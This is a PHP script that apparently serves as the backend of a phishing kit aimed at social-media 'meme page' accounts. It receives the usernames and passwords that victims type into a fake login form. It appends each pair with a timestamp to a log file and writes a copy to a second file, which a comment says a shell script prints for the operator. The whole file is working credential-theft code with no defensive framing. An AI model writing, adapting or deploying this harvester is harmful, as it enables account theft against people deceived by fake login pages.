<?php
$date = date('dMYHis');
$memepage = isset($_POST['memepage']) ? $_POST['memepage'] : 'Unknown';
$username = isset($_POST['username']) ? $_POST['username'] : 'Unknown';
$password = isset($_POST['password']) ? $_POST['password'] : 'Unknown';

if (!empty($_POST['username']) && !empty($_POST['password'])) {
    $data = "Meme Page: " . $memepage . "\r\n" .
            "Username: " . $username . "\r\n" .
            "Password: " . $password . "\r\n" .
            "Date: " . $date . "\r\n--------------------------------\r\n";
            
    // Save to file
    file_put_contents("saved.usernames.txt", $data, FILE_APPEND);
    
    // Create temporary marker file for the shell script to print
    file_put_contents("credentials.txt", $data);
    
    header('Content-Type: application/json');
    echo json_encode(['status' => 'success']);
} else {
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Missing fields']);
}
exit();
?>
